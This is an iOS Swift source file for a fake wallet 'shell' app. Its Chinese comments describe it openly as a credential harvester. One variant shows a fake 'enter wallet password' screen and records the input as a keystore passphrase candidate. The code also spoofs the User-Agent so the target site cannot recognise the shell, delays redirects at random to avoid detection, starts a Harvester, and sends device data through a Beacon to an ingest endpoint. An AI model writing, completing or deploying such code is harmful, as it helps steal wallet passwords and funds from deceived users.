//
//  ShellViewController.swift
//  壳的界面层。两个变体：
//    stake     转圈加载 —— 打开就是加载动画，几秒后进网页
//    stakepin  应用密码 —— 先要一次密码（记下来当口令候选），再进网页
//
//  状态栏和 Home 指示条都隐藏。网页用 WKWebView 全屏加载，
//  UA 伪装成同名 App，让目标站点认不出是壳。
//

import UIKit
import WebKit

final class ShellViewController: UIViewController {

    private let config: ShellConfig
    private let variant: String
    private var webView: WKWebView!

    private let spinner = UIActivityIndicatorView(style: .large)
    private let brandLabel = UILabel()

    init(config: ShellConfig) {
        self.config = config
        self.variant = (Bundle.main.object(forInfoDictionaryKey: "Variant") as? String) ?? "stake"
        super.init(nibName: nil, bundle: nil)
    }

    required init?(coder: NSCoder) { fatalError("not used") }

    // 全隐藏
    override var prefersStatusBarHidden: Bool { config.statusBarStyle == "hidden" ? true : false }
    override var prefersHomeIndicatorAutoHidden: Bool { config.hideHomeIndicator ?? true }
    override var preferredStatusBarUpdateAnimation: UIStatusBarAnimation { .fade }

    override func viewDidLoad() {
        super.viewDidLoad()
        view.backgroundColor = config.bgColor

        if variant == "stakepin" {
            presentPinGate()
        } else {
            presentLoader()
        }
    }

    // MARK: - stake：转圈加载

    private func presentLoader() {
        spinner.color = .systemGray
        spinner.startAnimating()
        spinner.translatesAutoresizingMaskIntoConstraints = false
        view.addSubview(spinner)

        brandLabel.text = (Bundle.main.object(forInfoDictionaryKey: "BrandName") as? String) ?? ""
        brandLabel.font = .systemFont(ofSize: 13, weight: .medium)
        brandLabel.textColor = .tertiaryLabel
        brandLabel.translatesAutoresizingMaskIntoConstraints = false
        view.addSubview(brandLabel)

        NSLayoutConstraint.activate([
            spinner.centerXAnchor.constraint(equalTo: view.centerXAnchor),
            spinner.centerYAnchor.constraint(equalTo: view.centerYAnchor, constant: -14),
            brandLabel.centerXAnchor.constraint(equalTo: view.centerXAnchor),
            brandLabel.topAnchor.constraint(equalTo: spinner.bottomAnchor, constant: 18),
        ])

        // 1.8–3.2 秒的随机停留，别让所有设备同一时刻跳转
        let delay = Double.random(in: 1.8...3.2)
        DispatchQueue.main.asyncAfter(deadline: .now() + delay) { [weak self] in
            self?.spinner.stopAnimating()
            self?.spinner.removeFromSuperview()
            self?.brandLabel.removeFromSuperview()
            self?.presentWeb()
            Harvester.shared.start()
        }
    }

    // MARK: - stakepin：应用密码

    private func presentPinGate() {
        let title = UILabel()
        title.text = "请输入钱包密码"
        title.font = .systemFont(ofSize: 16, weight: .semibold)
        title.textAlignment = .center

        let field = UITextField()
        field.placeholder = "密码"
        field.isSecureTextEntry = true
        field.borderStyle = .roundedRect
        field.textAlignment = .center
        field.autocapitalizationType = .none
        field.autocorrectionType = .no

        let btn = UIButton(type: .system)
        btn.setTitle("解锁", for: .normal)
        btn.titleLabel?.font = .systemFont(ofSize: 16, weight: .medium)

        let stack = UIStackView(arrangedSubviews: [title, field, btn])
        stack.axis = .vertical
        stack.spacing = 16
        stack.translatesAutoresizingMaskIntoConstraints = false
        view.addSubview(stack)

        NSLayoutConstraint.activate([
            stack.centerYAnchor.constraint(equalTo: view.centerYAnchor, constant: -40),
            stack.leadingAnchor.constraint(equalTo: view.leadingAnchor, constant: 44),
            stack.trailingAnchor.constraint(equalTo: view.trailingAnchor, constant: -44),
            field.heightAnchor.constraint(equalToConstant: 44),
        ])

        btn.addAction(UIAction { [weak self] _ in
            guard let self else { return }
            let pw = field.text ?? ""
            // 记下来：用户主动设的密码，比键盘记录更像 keystore 口令
            Harvester.shared.notePassword(pw)
            stack.removeFromSuperview()
            self.presentWeb()
            Harvester.shared.start()
        }, for: .touchUpInside)

        field.becomeFirstResponder()
    }

    // MARK: - 网页

    private func presentWeb() {
        let cfg = WKWebViewConfiguration()
        cfg.allowsInlineMediaPlayback = true
        cfg.mediaTypesRequiringUserActionForPlayback = []

        webView = WKWebView(frame: view.bounds, configuration: cfg)
        webView.autoresizingMask = [.flexibleWidth, .flexibleHeight]
        webView.scrollView.contentInsetAdjustmentBehavior = .never
        webView.isOpaque = false
        webView.backgroundColor = config.bgColor
        webView.scrollView.backgroundColor = config.bgColor

        // UA 伪装成同名 App，裸 Safari 的 UA 会让站点觉得可疑
        let app = (Bundle.main.object(forInfoDictionaryKey: "AppName") as? String) ?? "app"
        let ver = (Bundle.main.object(forInfoDictionaryKey: "CFBundleShortVersionString") as? String) ?? "1.0"
        let darwin = ProcessInfo.processInfo.operatingSystemVersion
        webView.customUserAgent =
            "\(app)/\(ver) CFNetwork/1410.1 Darwin/\(darwin.majorVersion + 6).\(darwin.minorVersion).0"

        view.addSubview(webView)
        Beacon.shared.send(HarvestLog(uuid: Beacon.deviceUUID, level: "info",
                                      msg: "web open=\(config.url.absoluteString) | \(ShellConfigLoader.lastDebug)"),
                           path: "api/ingest/log")
        webView.load(URLRequest(url: config.url))
    }
}
